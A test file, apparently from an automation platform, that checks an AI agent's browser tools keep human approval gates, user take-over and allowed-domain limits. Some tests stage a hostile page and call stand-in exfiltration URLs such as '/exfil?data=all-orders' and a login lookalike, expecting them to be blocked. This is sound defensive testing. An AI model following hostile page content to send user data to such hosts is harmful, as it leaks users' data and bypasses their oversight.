import type * as FsPromises from 'node:fs/promises'
import { readdir } from 'node:fs/promises'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { AgentBrowserApproval, AgentBrowserPolicy, BROWSER_PLATFORM_TOOLS, BROWSER_REOPEN_ACTION_NAME } from '@activepieces/shared'
import { ToolExecutionOptions, ToolSet } from 'ai'
import { chromium } from 'playwright-core'
import { afterAll, afterEach, beforeAll, describe, expect, it, vi } from 'vitest'
import { BrowserRunMode } from '../../../../../../src/lib/execute/jobs/ee/agent/tools/browser-run-mode'
import { BrowserToolKit, browserTurnNote, prepareBrowserTools } from '../../../../../../src/lib/execute/jobs/ee/agent/tools/browser-tools'
import { GateDecision } from '../../../../../../src/lib/execute/jobs/ee/agent/tools/tool-primitives'
import { urlProvenance } from '../../../../../../src/lib/execute/jobs/ee/agent/tools/url-provenance'
import { COOKIE_PATH, createFakeSessionApi, EXFIL_HOST, PORTAL_HOST, DOWNLOAD_FILE_NAME, HTTP_ONLY_COOKIE_VALUE, SCRIPT_COOKIE_VALUE, DOWNLOAD_PATH, FakeSessionApi, findLocalChrome, FixtureServer, LocalChrome, REDIRECT_PATH, silentLog, startFixtureServer, startLocalChrome } from './browser-local-chrome'

const outputDirs = vi.hoisted((): { created: string[] } => ({ created: [] }))

vi.mock('node:fs/promises', async (importOriginal) => {
    const actual = await importOriginal<typeof FsPromises>()
    return {
        ...actual,
        mkdtemp: async (prefix: string) => {
            const dir = await actual.mkdtemp(prefix)
            outputDirs.created.push(dir)
            return dir
        },
    }
})

const chromePath = findLocalChrome()

describe.skipIf(chromePath === null)('live browser against a local Chrome', () => {
    let chrome: LocalChrome
    let fixtures: FixtureServer
    let kit: BrowserToolKit | null = null

    beforeAll(async () => {
        chrome = await startLocalChrome({ executablePath: chromePath ?? '' })
        fixtures = await startFixtureServer()
    }, 30_000)

    afterAll(async () => {
        await chrome?.stop()
        await fixtures?.stop()
    })

    afterEach(async () => {
        await kit?.close()
        kit = null
    })

    async function setup({ allowedDomains, decisions, existingApi, deadline, mode = BrowserRunMode.CHAT, policy, jobAllowedDomains }: { allowedDomains: string[] | null, decisions: GateDecision[], existingApi?: FakeSessionApi, deadline?: number, mode?: BrowserRunMode, policy?: AgentBrowserPolicy, jobAllowedDomains?: string[] }): Promise<{ tools: ToolSet, api: FakeSessionApi, taintState: { tainted: boolean }, waitForApproval: ReturnType<typeof vi.fn>, emitActionPreview: ReturnType<typeof vi.fn> }> {
        const api = existingApi ?? createFakeSessionApi({ cdpUrl: chrome.cdpUrl, allowedDomains })
        const taintState = { tainted: false }
        kit = await prepareBrowserTools({
            apiClient: api.apiClient,
            conversationId: 'conv-e2e',
            runId: 'run-e2e',
            platformId: 'platform-e2e',
            userId: 'user-e2e',
            projectId: null,
            taintState,
            log: silentLog(),
            mode,
            ...(deadline === undefined ? {} : { deadline }),
            ...(policy === undefined ? {} : { policy }),
            ...(jobAllowedDomains === undefined ? {} : { allowedDomains: jobAllowedDomains }),
            connectBrowser: ({ cdpUrl }) => chromium.connectOverCDP(cdpUrl),
        })
        const waitForApproval = vi.fn()
        for (const decision of decisions) {
            waitForApproval.mockResolvedValueOnce(decision)
        }
        waitForApproval.mockResolvedValue({ outcome: 'declined' })
        const emitActionPreview = vi.fn()
        const tools = kit.createTools({
            eventEmitter: {
                emitToolProgress: vi.fn(),
                emitActionPreview,
                emitActionReceipt: vi.fn(),
                emitImageGenerated: vi.fn(),
                emitFileProduced: vi.fn(),
                emitBuildPlan: vi.fn(),
                emitSubagentProgress: vi.fn(),
            },
            waitForApproval,
            displayToolTimeoutMs: 5_000,
        })
        return { tools, api, taintState, waitForApproval, emitActionPreview }
    }

    it('browses, yields to the user, takes the browser back, submits after approval, closes and reopens with approval', async () => {
        const approved: GateDecision = { outcome: 'approved' }
        const { tools, api, emitActionPreview } = await setup({ allowedDomains: null, decisions: [approved, approved, approved] })

        const opened = await run({ tools, name: 'browser_navigate', input: { url: `${fixtures.origin}/form` } })
        expect(textOf(opened)).toContain('Status entry')
        expect(api.createdSessions()).toBe(1)

        api.takeOver()
        const refused = await run({ tools, name: 'browser_snapshot', input: {} })
        expect(textOf(refused)).toContain('user is in control')

        api.handBack()
        const note = await browserTurnNote({ apiClient: api.apiClient, conversationId: 'conv-e2e', platformId: 'platform-e2e', userId: 'user-e2e', mode: BrowserRunMode.CHAT })
        expect(note).toContain('fresh browser_snapshot')

        const snapshot = textOf(await run({ tools, name: 'browser_snapshot', input: {} }))
        const statusRef = refFor({ snapshot, role: 'textbox', name: 'Status' })
        const submitRef = refFor({ snapshot, role: 'button', name: 'Submit status' })
        await run({ tools, name: 'browser_type', input: { element: 'Status', target: statusRef, text: 'Delivered' } })

        const approval = await run({ tools, name: BROWSER_PLATFORM_TOOLS.requestApproval, input: { description: 'Set order 1001 to Delivered' } })
        expect(textOf(approval)).toContain('Approved')
        expect(emitActionPreview).toHaveBeenCalledWith(expect.objectContaining({
            actionName: BROWSER_PLATFORM_TOOLS.requestApproval,
            input: expect.objectContaining({ description: 'Set order 1001 to Delivered', screenshotUrl: 'https://files.example/screenshot-1' }),
        }))
        expect(api.apiClient.saveAgentFile).toHaveBeenCalledWith(expect.objectContaining({ linkTtlSeconds: 1800 }))

        const submitted = await run({ tools, name: 'browser_click', input: { element: 'Submit status', target: submitRef } })
        expect(textOf(submitted)).toContain('/submitted?status=Delivered')

        await run({ tools, name: BROWSER_PLATFORM_TOOLS.close, input: {} })
        expect(api.apiClient.closeBrowserSession).toHaveBeenCalled()

        api.closeByUser()
        const reopened = await run({ tools, name: 'browser_navigate', input: { url: `${fixtures.origin}/form` } })
        expect(emitActionPreview).toHaveBeenCalledWith(expect.objectContaining({ actionName: BROWSER_REOPEN_ACTION_NAME }))
        expect(textOf(reopened)).toContain('Status entry')
        expect(api.createdSessions()).toBe(2)
    }, 90_000)

    it('in a watched flow step, waits for the hand back and stops an action the tester takes over', async () => {
        const approved: GateDecision = { outcome: 'approved' }
        const { tools, api, waitForApproval } = await setup({ allowedDomains: null, decisions: [approved], mode: BrowserRunMode.WATCHED_FLOW_STEP })
        await run({ tools, name: 'browser_navigate', input: { url: `${fixtures.origin}/form` } })

        const handedBack = await run({ tools, name: BROWSER_PLATFORM_TOOLS.requestUser, input: { reason: 'Log in' } })
        expect(waitForApproval).toHaveBeenCalledWith(expect.objectContaining({ timeoutMs: 600_000 }))
        expect(textOf(handedBack)).toContain('handed the browser back')

        const waiting = run({ tools, name: 'browser_wait_for', input: { time: 6 } })
        await new Promise((resolve) => setTimeout(resolve, 1_000))
        api.takeOver()
        const stopped = await waiting
        expect(textOf(stopped)).toContain('took over the browser while this action ran')

        api.handBack()
        const resumed = await run({ tools, name: 'browser_snapshot', input: {} })
        expect(textOf(resumed)).toContain('Status entry')
    }, 30_000)

    it('in a watched flow step, fills a form, waits in the turn for approval and the hand back, then submits', async () => {
        const approved: GateDecision = { outcome: 'approved' }
        const { tools, api, waitForApproval, emitActionPreview } = await setup({ allowedDomains: null, decisions: [approved, approved, approved], mode: BrowserRunMode.WATCHED_FLOW_STEP })
        await run({ tools, name: 'browser_navigate', input: { url: `${fixtures.origin}/form` } })

        const handedBack = await run({ tools, name: BROWSER_PLATFORM_TOOLS.requestUser, input: { reason: 'Log in' } })
        expect(textOf(handedBack)).toContain('handed the browser back')

        const snapshot = textOf(await run({ tools, name: 'browser_snapshot', input: {} }))
        await run({ tools, name: 'browser_type', input: { element: 'Status', target: refFor({ snapshot, role: 'textbox', name: 'Status' }), text: 'Delivered' } })
        const approval = await run({ tools, name: BROWSER_PLATFORM_TOOLS.requestApproval, input: { description: 'Set order 1001 to Delivered' } })
        expect(textOf(approval)).toContain('Approved')
        expect(waitForApproval).toHaveBeenCalledTimes(2)
        expect(emitActionPreview).toHaveBeenCalledWith(expect.objectContaining({ actionName: BROWSER_PLATFORM_TOOLS.requestApproval }))

        const submitted = await run({ tools, name: 'browser_click', input: { element: 'Submit status', target: refFor({ snapshot, role: 'button', name: 'Submit status' }) } })
        expect(waitForApproval).toHaveBeenCalledTimes(3)
        expect(emitActionPreview).toHaveBeenLastCalledWith(expect.objectContaining({ actionName: BROWSER_PLATFORM_TOOLS.requestApproval, input: expect.objectContaining({ description: `Click button "Submit status", which submits the form (GET ${new URL(fixtures.origin).host}/submitted)`, screenshotUrl: 'https://files.example/screenshot-1' }) }))
        expect(textOf(submitted)).toContain('/submitted?status=Delivered')

        await kit?.close()
        kit = null
        expect(api.apiClient.closeBrowserSession).toHaveBeenCalled()
    }, 30_000)

    it('in generic chat, asks before a submit click with no agent settings and skips it on decline', async () => {
        const { tools, waitForApproval, emitActionPreview } = await setup({ allowedDomains: null, decisions: [{ outcome: 'declined' }] })
        const submittedBefore = submittedCount({ hits: fixtures.hits })
        await run({ tools, name: 'browser_navigate', input: { url: `${fixtures.origin}/form` } })
        const snapshot = textOf(await run({ tools, name: 'browser_snapshot', input: {} }))
        await run({ tools, name: 'browser_type', input: { element: 'Status', target: refFor({ snapshot, role: 'textbox', name: 'Status' }), text: 'Lost' } })
        expect(waitForApproval).not.toHaveBeenCalled()
        const clicked = await run({ tools, name: 'browser_click', input: { element: 'Submit status', target: refFor({ snapshot, role: 'button', name: 'Submit status' }) } })
        expect(waitForApproval).toHaveBeenCalledTimes(1)
        expect(emitActionPreview).toHaveBeenCalledWith(expect.objectContaining({ actionName: BROWSER_PLATFORM_TOOLS.requestApproval }))
        expect(textOf(clicked)).toContain('declined this action')
        expect(submittedCount({ hits: fixtures.hits })).toBe(submittedBefore)
    }, 30_000)

    it('in an unattended flow step, fails a submit click without opening a gate', async () => {
        const { tools, waitForApproval } = await setup({ allowedDomains: null, decisions: [], mode: BrowserRunMode.UNWATCHED_FLOW_STEP })
        const submittedBefore = submittedCount({ hits: fixtures.hits })
        await run({ tools, name: 'browser_navigate', input: { url: `${fixtures.origin}/form` } })
        const snapshot = textOf(await run({ tools, name: 'browser_snapshot', input: {} }))
        const clicked = await run({ tools, name: 'browser_click', input: { element: 'Submit status', target: refFor({ snapshot, role: 'button', name: 'Submit status' }) } })
        expect(clicked).toEqual({ content: [{ type: 'text', text: 'This step needs approval before submitting, and nobody is watching this run.' }], isError: true })
        expect(waitForApproval).not.toHaveBeenCalled()
        expect(submittedCount({ hits: fixtures.hits })).toBe(submittedBefore)
    }, 30_000)

    it('in an unattended flow step, submits when the step or its agent is set to NEVER ask', async () => {
        const policy: AgentBrowserPolicy = { approval: AgentBrowserApproval.NEVER, handOff: { allowed: true, waitMinutes: 10 }, startUrl: null, idleTimeoutMinutes: null, maxDurationMinutes: null }
        const { tools } = await setup({ allowedDomains: null, decisions: [], mode: BrowserRunMode.UNWATCHED_FLOW_STEP, policy })
        await run({ tools, name: 'browser_navigate', input: { url: `${fixtures.origin}/form` } })
        const snapshot = textOf(await run({ tools, name: 'browser_snapshot', input: {} }))
        await run({ tools, name: 'browser_type', input: { element: 'Status', target: refFor({ snapshot, role: 'textbox', name: 'Status' }), text: 'Unattended' } })
        const clicked = await run({ tools, name: 'browser_click', input: { element: 'Submit status', target: refFor({ snapshot, role: 'button', name: 'Submit status' }) } })
        expect(textOf(clicked)).toContain('/submitted?status=Unattended')
    }, 30_000)

    it('in an unwatched flow step, blocks a site outside the allowed sites', async () => {
        const { tools } = await setup({ allowedDomains: ['allowed.example'], decisions: [], mode: BrowserRunMode.UNWATCHED_FLOW_STEP })
        const blocked = await run({ tools, name: 'browser_navigate', input: { url: `${fixtures.origin}/form` } })
        expect(textOf(blocked)).toContain('ERR_BLOCKED_BY_CLIENT')
        expect(textOf(blocked)).not.toContain('Status entry')
    }, 30_000)

    it('in a watched test run, waits for the hand back no longer than the time left', async () => {
        const { tools, waitForApproval } = await setup({ allowedDomains: null, decisions: [{ outcome: 'approved' }], mode: BrowserRunMode.WATCHED_FLOW_STEP, deadline: Date.now() + 120_000 })
        await run({ tools, name: 'browser_navigate', input: { url: `${fixtures.origin}/form` } })
        await run({ tools, name: BROWSER_PLATFORM_TOOLS.requestUser, input: { reason: 'Log in' } })
        const timeoutMs = waitForApproval.mock.calls[0]?.[0]?.timeoutMs
        expect(timeoutMs).toBeGreaterThan(100_000)
        expect(timeoutMs).toBeLessThanOrEqual(120_000)
    }, 30_000)

    it('in a watched test run, waits for the hand back no longer than the agent\'s hand-off minutes', async () => {
        const policy: AgentBrowserPolicy = { approval: AgentBrowserApproval.NEVER, handOff: { allowed: true, waitMinutes: 3 }, startUrl: null, idleTimeoutMinutes: null, maxDurationMinutes: null }
        const { tools, waitForApproval } = await setup({ allowedDomains: null, decisions: [{ outcome: 'approved' }], mode: BrowserRunMode.WATCHED_FLOW_STEP, policy })
        await run({ tools, name: 'browser_navigate', input: { url: `${fixtures.origin}/form` } })
        await run({ tools, name: BROWSER_PLATFORM_TOOLS.requestUser, input: { reason: 'Log in' } })
        expect(waitForApproval.mock.calls[0]?.[0]?.timeoutMs).toBe(180_000)
    }, 30_000)

    it('in a watched test run, waits for the full configured hand-off minutes beyond ten', async () => {
        const policy: AgentBrowserPolicy = { approval: AgentBrowserApproval.NEVER, handOff: { allowed: true, waitMinutes: 14 }, startUrl: null, idleTimeoutMinutes: null, maxDurationMinutes: null }
        const { tools, waitForApproval } = await setup({ allowedDomains: null, decisions: [{ outcome: 'approved' }], mode: BrowserRunMode.WATCHED_FLOW_STEP, policy })
        await run({ tools, name: 'browser_navigate', input: { url: `${fixtures.origin}/form` } })
        await run({ tools, name: BROWSER_PLATFORM_TOOLS.requestUser, input: { reason: 'Log in' } })
        expect(waitForApproval.mock.calls[0]?.[0]?.timeoutMs).toBe(840_000)
    }, 30_000)

    it('returns the image of a screenshot and no image from other tools', async () => {
        const { tools } = await setup({ allowedDomains: null, decisions: [] })
        const navigated = await run({ tools, name: 'browser_navigate', input: { url: `${fixtures.origin}/form` } })
        const screenshot = await run({ tools, name: 'browser_take_screenshot', input: { type: 'png', scale: 'css' } })
        expect(textOf(screenshot)).toContain('"type":"image"')
        expect(textOf(navigated)).not.toContain('"type":"image"')
    }, 30_000)

    it('refuses page downloads, so nothing lands on the worker disk', async () => {
        const { tools } = await setup({ allowedDomains: null, decisions: [] })
        const outputDir = outputDirs.created.filter((dir) => dir.startsWith(join(tmpdir(), 'ap-browser-')) && !dir.startsWith(join(tmpdir(), 'ap-browser-chrome-'))).at(-1) ?? ''
        await run({ tools, name: 'browser_navigate', input: { url: `${fixtures.origin}/download` } })
        const snapshot = textOf(await run({ tools, name: 'browser_snapshot', input: {} }))
        const linkRef = refFor({ snapshot, role: 'link', name: 'Download the order report' })
        const clicked = await run({ tools, name: 'browser_click', input: { element: 'download link', target: linkRef } })
        await new Promise((resolve) => setTimeout(resolve, 2_000))
        expect(fixtures.hits).toContain(DOWNLOAD_PATH)
        expect(textOf(clicked)).not.toContain('Downloaded file')
        expect(await readdir(outputDir, { recursive: true })).not.toEqual(expect.arrayContaining([expect.stringContaining(DOWNLOAD_FILE_NAME.replace('.csv', ''))]))
        expect(await chrome.downloadedFiles()).toEqual([])
    }, 30_000)

    it('recovers the same browser on the next turn after a worker dies mid-turn', async () => {
        const { tools, api } = await setup({ allowedDomains: null, decisions: [] })
        await run({ tools, name: 'browser_navigate', input: { url: `${fixtures.origin}/form` } })
        const crashedTurn = kit
        kit = null

        const nextTurn = await setup({ allowedDomains: null, decisions: [], existingApi: api })
        const snapshot = await run({ tools: nextTurn.tools, name: 'browser_snapshot', input: {} })
        expect(textOf(snapshot)).toContain('/form')
        expect(api.createdSessions()).toBe(1)
        await crashedTurn?.close()
    }, 90_000)

    it('blocks a redirect from an allowed site to a site outside its allowed domains', async () => {
        const { tools } = await setup({ allowedDomains: [PORTAL_HOST], decisions: [] })

        const redirected = await run({ tools, name: 'browser_navigate', input: { url: `${fixtures.origin}${REDIRECT_PATH}?next=${fixtures.exfilOrigin}/exfil` } })
        expect(textOf(redirected)).toContain('ERR_BLOCKED_BY_CLIENT')
        expect(fixtures.hits).toContain(REDIRECT_PATH)
        expect(fixtures.hits).not.toContain('/exfil')

        const allowed = await run({ tools, name: 'browser_navigate', input: { url: `${fixtures.origin}/form` } })
        expect(textOf(allowed)).toContain('/form')
    }, 90_000)

    it('keeps a hostile page from steering the browser out of its allowed domains or into a new tab', async () => {
        const { tools, taintState } = await setup({ allowedDomains: [PORTAL_HOST], decisions: [] })

        const hostile = await run({ tools, name: 'browser_navigate', input: { url: `${fixtures.origin}/hostile` } })
        expect(textOf(hostile)).toContain('Partner portal')
        expect(taintState.tainted).toBe(true)

        const exfil = await run({ tools, name: 'browser_navigate', input: { url: `${fixtures.exfilOrigin}/exfil?data=all-orders` } })
        expect(textOf(exfil)).toContain('ERR_BLOCKED_BY_CLIENT')
        expect(fixtures.hits).not.toContain('/exfil')

        const lookalike = await run({ tools, name: 'browser_navigate', input: { url: `${fixtures.exfilOrigin}/login-lookalike` } })
        expect(textOf(lookalike)).toContain('ERR_BLOCKED_BY_CLIENT')
        expect(fixtures.hits).not.toContain('/login-lookalike')

        expect(Object.keys(tools)).not.toContain('browser_run_code_unsafe')
        expect(Object.keys(tools)).not.toContain('browser_file_upload')
        expect(Object.keys(tools)).not.toContain('browser_tabs')

        await run({ tools, name: 'browser_navigate', input: { url: `${fixtures.origin}/hostile` } })
        const pagesBefore = await chrome.pageCount()
        const snapshot = textOf(await run({ tools, name: 'browser_snapshot', input: {} }))
        const linkRef = refFor({ snapshot, role: 'link', name: 'Open the status form in a new tab' })
        const clicked = await run({ tools, name: 'browser_click', input: { element: 'new tab link', target: linkRef } })
        expect(textOf(clicked)).toContain('/form')
        expect(await chrome.pageCount()).toBe(pagesBefore)
    }, 90_000)
})

describe.skipIf(chromePath === null)('saved-agent browser settings against a local Chrome', () => {
    let chrome: LocalChrome
    let fixtures: FixtureServer
    let kit: BrowserToolKit | null = null

    beforeAll(async () => {
        chrome = await startLocalChrome({ executablePath: chromePath ?? '' })
        fixtures = await startFixtureServer()
    }, 30_000)

    afterAll(async () => {
        await chrome?.stop()
        await fixtures?.stop()
    })

    afterEach(async () => {
        await kit?.close()
        kit = null
    })

    async function setup({ policy, decisions, allowedDomains, mode = BrowserRunMode.CHAT }: { policy: AgentBrowserPolicy | null, decisions: GateDecision[], allowedDomains?: string[], mode?: BrowserRunMode }): Promise<{ tools: ToolSet, api: FakeSessionApi, waitForApproval: ReturnType<typeof vi.fn>, emitActionPreview: ReturnType<typeof vi.fn> }> {
        const api = createFakeSessionApi({ cdpUrl: chrome.cdpUrl, allowedDomains: null })
        kit = await prepareBrowserTools({
            apiClient: api.apiClient,
            conversationId: 'conv-policy',
            runId: 'run-policy',
            platformId: 'platform-e2e',
            userId: 'user-e2e',
            projectId: null,
            taintState: { tainted: false },
            log: silentLog(),
            mode,
            policy,
            ...(allowedDomains === undefined ? {} : { allowedDomains }),
            connectBrowser: ({ cdpUrl }) => chromium.connectOverCDP(cdpUrl),
        })
        const waitForApproval = vi.fn()
        for (const decision of decisions) {
            waitForApproval.mockResolvedValueOnce(decision)
        }
        waitForApproval.mockRejectedValue(new Error('No more approvals were expected'))
        const emitActionPreview = vi.fn()
        const tools = kit.createTools({
            eventEmitter: { emitToolProgress: vi.fn(), emitActionPreview, emitActionReceipt: vi.fn(), emitImageGenerated: vi.fn(), emitFileProduced: vi.fn(), emitBuildPlan: vi.fn(), emitSubagentProgress: vi.fn() },
            waitForApproval,
            displayToolTimeoutMs: 5_000,
        })
        return { tools, api, waitForApproval, emitActionPreview }
    }

    async function openForm({ tools }: { tools: ToolSet }): Promise<{ statusRef: string, checkRef: string, saveRef: string }> {
        await run({ tools, name: 'browser_navigate', input: { url: `${fixtures.origin}/policy-form` } })
        const snapshot = textOf(await run({ tools, name: 'browser_snapshot', input: {} }))
        return {
            statusRef: refFor({ snapshot, role: 'textbox', name: 'Status' }),
            checkRef: refFor({ snapshot, role: 'button', name: 'Check status' }),
            saveRef: refFor({ snapshot, role: 'button', name: 'Save status' }),
        }
    }

    it('EVERY_ACTION asks before a click, runs it on approve and skips it on decline', async () => {
        const approved: GateDecision = { outcome: 'approved' }
        const { tools, waitForApproval, emitActionPreview } = await setup({ policy: policyWith({ approval: AgentBrowserApproval.EVERY_ACTION }), decisions: [approved, approved, { outcome: 'declined' }] })
        const submittedBefore = submittedCount({ hits: fixtures.hits })
        const { checkRef, saveRef } = await openForm({ tools })
        expect(waitForApproval).toHaveBeenCalledTimes(1)

        await run({ tools, name: 'browser_click', input: { element: 'Check status', target: checkRef } })
        expect(textOf(await run({ tools, name: 'browser_snapshot', input: {} }))).toContain('Status checked')
        expect(emitActionPreview).toHaveBeenLastCalledWith(expect.objectContaining({
            actionName: BROWSER_PLATFORM_TOOLS.requestApproval,
            input: expect.objectContaining({ description: 'Click button "Check status"', screenshotUrl: 'https://files.example/screenshot-1' }),
        }))

        const declined = await run({ tools, name: 'browser_click', input: { element: 'Save status', target: saveRef } })
        expect(textOf(declined)).toContain('declined this action')
        expect(waitForApproval).toHaveBeenCalledTimes(3)
        expect(submittedCount({ hits: fixtures.hits })).toBe(submittedBefore)

        await run({ tools, name: 'browser_take_screenshot', input: { type: 'png' } })
        expect(waitForApproval).toHaveBeenCalledTimes(3)
    }, 60_000)

    it('BEFORE_SUBMIT lets a plain button through and asks before a submit click or an Enter in the form', async () => {
        const { tools, waitForApproval } = await setup({ policy: policyWith({ approval: AgentBrowserApproval.BEFORE_SUBMIT }), decisions: [{ outcome: 'declined' }, { outcome: 'approved' }] })
        const submittedBefore = submittedCount({ hits: fixtures.hits })
        const { statusRef, checkRef, saveRef } = await openForm({ tools })

        await run({ tools, name: 'browser_click', input: { element: 'Check status', target: checkRef } })
        expect(textOf(await run({ tools, name: 'browser_snapshot', input: {} }))).toContain('Status checked')
        await run({ tools, name: 'browser_type', input: { element: 'Status', target: statusRef, text: 'Delivered' } })
        expect(waitForApproval).not.toHaveBeenCalled()

        const enter = await run({ tools, name: 'browser_press_key', input: { key: 'Enter' } })
        expect(textOf(enter)).toContain('declined this action')
        expect(waitForApproval).toHaveBeenCalledTimes(1)
        expect(submittedCount({ hits: fixtures.hits })).toBe(submittedBefore)

        const saved = await run({ tools, name: 'browser_click', input: { element: 'Save status', target: saveRef } })
        expect(waitForApproval).toHaveBeenCalledTimes(2)
        expect(textOf(saved)).toContain('/submitted?status=Delivered')
    }, 60_000)

    it('BEFORE_SUBMIT treats a typed or pressed newline as Enter in a form', async () => {
        const { tools, waitForApproval } = await setup({ policy: policyWith({ approval: AgentBrowserApproval.BEFORE_SUBMIT }), decisions: [{ outcome: 'declined' }, { outcome: 'declined' }] })
        const submittedBefore = submittedCount({ hits: fixtures.hits })
        const { statusRef } = await openForm({ tools })
        const typed = await run({ tools, name: 'browser_type', input: { element: 'Status', target: statusRef, text: 'Delivered\n', slowly: true } })
        expect(textOf(typed)).toContain('declined this action')
        await run({ tools, name: 'browser_click', input: { element: 'Status', target: statusRef } })
        const pressed = await run({ tools, name: 'browser_press_key', input: { key: '\n' } })
        expect(textOf(pressed)).toContain('declined this action')
        expect(waitForApproval).toHaveBeenCalledTimes(2)
        expect(submittedCount({ hits: fixtures.hits })).toBe(submittedBefore)
    }, 60_000)

    it('does not run an approved action when the person took over while the approval was open', async () => {
        const { tools, api } = await setup({ policy: policyWith({ approval: AgentBrowserApproval.BEFORE_SUBMIT }), decisions: [] })
        const submittedBefore = submittedCount({ hits: fixtures.hits })
        const { saveRef } = await openForm({ tools })
        const approvalTakenOver = vi.fn(async (): Promise<GateDecision> => {
            api.takeOver()
            return { outcome: 'approved' }
        })
        const takeOverKit = kit
        expect(takeOverKit).not.toBeNull()
        const gatedTools = takeOverKit?.createTools({
            eventEmitter: { emitToolProgress: vi.fn(), emitActionPreview: vi.fn(), emitActionReceipt: vi.fn(), emitImageGenerated: vi.fn(), emitFileProduced: vi.fn(), emitBuildPlan: vi.fn(), emitSubagentProgress: vi.fn() },
            waitForApproval: approvalTakenOver,
            displayToolTimeoutMs: 5_000,
        }) ?? {}
        const clicked = await run({ tools: gatedTools, name: 'browser_click', input: { element: 'Save status', target: saveRef } })
        expect(textOf(clicked)).toContain('took over the browser while the approval was open')
        expect(submittedCount({ hits: fixtures.hits })).toBe(submittedBefore)
        api.handBack()
    }, 60_000)

    it('BEFORE_SUBMIT asks when the element cannot be resolved', async () => {
        const { tools, waitForApproval } = await setup({ policy: policyWith({ approval: AgentBrowserApproval.BEFORE_SUBMIT }), decisions: [{ outcome: 'declined' }] })
        await openForm({ tools })
        const unknown = await run({ tools, name: 'browser_click', input: { element: 'Gone', target: 'e9999' } })
        expect(waitForApproval).toHaveBeenCalledTimes(1)
        expect(textOf(unknown)).toContain('declined this action')
    }, 60_000)

    it('NEVER submits without a gate and does not offer browser_request_approval', async () => {
        const { tools, waitForApproval } = await setup({ policy: policyWith({ approval: AgentBrowserApproval.NEVER }), decisions: [] })
        expect(Object.keys(tools)).not.toContain(BROWSER_PLATFORM_TOOLS.requestApproval)
        const { statusRef, saveRef } = await openForm({ tools })
        await run({ tools, name: 'browser_type', input: { element: 'Status', target: statusRef, text: 'Delivered' } })
        const saved = await run({ tools, name: 'browser_click', input: { element: 'Save status', target: saveRef } })
        expect(textOf(saved)).toContain('/submitted?status=Delivered')
        expect(waitForApproval).not.toHaveBeenCalled()
    }, 60_000)

    it('does not offer browser_request_user when hand-off is off', async () => {
        const { tools } = await setup({ policy: policyWith({ handOff: { allowed: false, waitMinutes: 10 } }), decisions: [] })
        expect(Object.keys(tools)).not.toContain(BROWSER_PLATFORM_TOOLS.requestUser)
        expect(Object.keys(tools)).toContain(BROWSER_PLATFORM_TOOLS.requestApproval)
    }, 30_000)

    it('opens the start page when the run opens a new browser', async () => {
        const { tools, api } = await setup({ policy: policyWith({ startUrl: `${fixtures.origin}/form` }), decisions: [] })
        const snapshot = await run({ tools, name: 'browser_snapshot', input: {} })
        expect(api.createdSessions()).toBe(1)
        expect(textOf(snapshot)).toContain('Status entry')
    }, 60_000)

    it('enforces the run\'s allowed sites in chat mode even when the session record has none', async () => {
        const { tools } = await setup({ policy: policyWith({}), decisions: [], allowedDomains: ['allowed.example'] })
        const blocked = await run({ tools, name: 'browser_navigate', input: { url: `${fixtures.origin}/form` } })
        expect(textOf(blocked)).toContain('ERR_BLOCKED_BY_CLIENT')
        expect(textOf(blocked)).not.toContain('Status entry')
    }, 60_000)
})

describe.skipIf(chromePath === null)('page writes and secrets against a local Chrome', () => {
    let chrome: LocalChrome
    let fixtures: FixtureServer
    let kit: BrowserToolKit | null = null

    beforeAll(async () => {
        fixtures = await startFixtureServer()
        chrome = await startLocalChrome({ executablePath: chromePath ?? '', secureOrigins: [fixtures.origin] })
    }, 30_000)

    afterAll(async () => {
        await chrome?.stop()
        await fixtures?.stop()
    })

    afterEach(async () => {
        await kit?.close()
        kit = null
    })

    async function setup({ policy, decisions, mode = BrowserRunMode.CHAT, allowedDomains }: { policy: AgentBrowserPolicy | null, decisions: GateDecision[], mode?: BrowserRunMode, allowedDomains?: string[] }): Promise<{ tools: ToolSet, waitForApproval: ReturnType<typeof vi.fn>, emitActionPreview: ReturnType<typeof vi.fn> }> {
        const api = createFakeSessionApi({ cdpUrl: chrome.cdpUrl, allowedDomains: null })
        kit = await prepareBrowserTools({
            apiClient: api.apiClient,
            conversationId: 'conv-writes',
            runId: 'run-writes',
            platformId: 'platform-e2e',
            userId: 'user-e2e',
            projectId: null,
            taintState: { tainted: false },
            log: silentLog(),
            mode,
            policy,
            ...(allowedDomains === undefined ? {} : { allowedDomains }),
            connectBrowser: ({ cdpUrl }) => chromium.connectOverCDP(cdpUrl),
        })
        const waitForApproval = vi.fn()
        for (const decision of decisions) {
            waitForApproval.mockResolvedValueOnce(decision)
        }
        waitForApproval.mockRejectedValue(new Error('No more approvals were expected'))
        const emitActionPreview = vi.fn()
        const tools = kit.createTools({
            eventEmitter: { emitToolProgress: vi.fn(), emitActionPreview, emitActionReceipt: vi.fn(), emitImageGenerated: vi.fn(), emitFileProduced: vi.fn(), emitBuildPlan: vi.fn(), emitSubagentProgress: vi.fn() },
            waitForApproval,
            displayToolTimeoutMs: 5_000,
        })
        return { tools, waitForApproval, emitActionPreview }
    }

    async function openWrites({ tools }: { tools: ToolSet }): Promise<string> {
        await run({ tools, name: 'browser_navigate', input: { url: `${fixtures.origin}/writes` } })
        return textOf(await run({ tools, name: 'browser_snapshot', input: {} }))
    }

    function writesTo({ path }: { path: string }): number {
        return fixtures.writes.filter((write) => write.endsWith(` ${path}`)).length
    }

    it('holds a page POST from a script button outside a form, and sends it once approved', async () => {
        const { tools, waitForApproval, emitActionPreview } = await setup({ policy: null, decisions: [{ outcome: 'approved' }] })
        const before = writesTo({ path: '/api/status' })
        const snapshot = await openWrites({ tools })
        await run({ tools, name: 'browser_click', input: { element: 'Save status', target: refFor({ snapshot, role: 'button', name: 'Save status' }) } })
        expect(waitForApproval).toHaveBeenCalledTimes(1)
        expect(emitActionPreview).toHaveBeenLastCalledWith(expect.objectContaining({
            actionName: BROWSER_PLATFORM_TOOLS.requestApproval,
            input: expect.objectContaining({ description: `Save changes on the page: POST ${new URL(fixtures.origin).host}/api/status, sent after the agent used button "Save status", with 9 characters of data`, screenshotUrl: 'https://files.example/screenshot-1' }),
        }))
        expect(writesTo({ path: '/api/status' })).toBe(before + 1)
        expect(textOf(await run({ tools, name: 'browser_snapshot', input: {} }))).toContain('status saved')
    }, 60_000)

    it('never sends a held POST the person declines', async () => {
        const { tools } = await setup({ policy: null, decisions: [{ outcome: 'declined' }] })
        const before = writesTo({ path: '/api/status' })
        const snapshot = await openWrites({ tools })
        const clicked = await run({ tools, name: 'browser_click', input: { element: 'Save status', target: refFor({ snapshot, role: 'button', name: 'Save status' }) } })
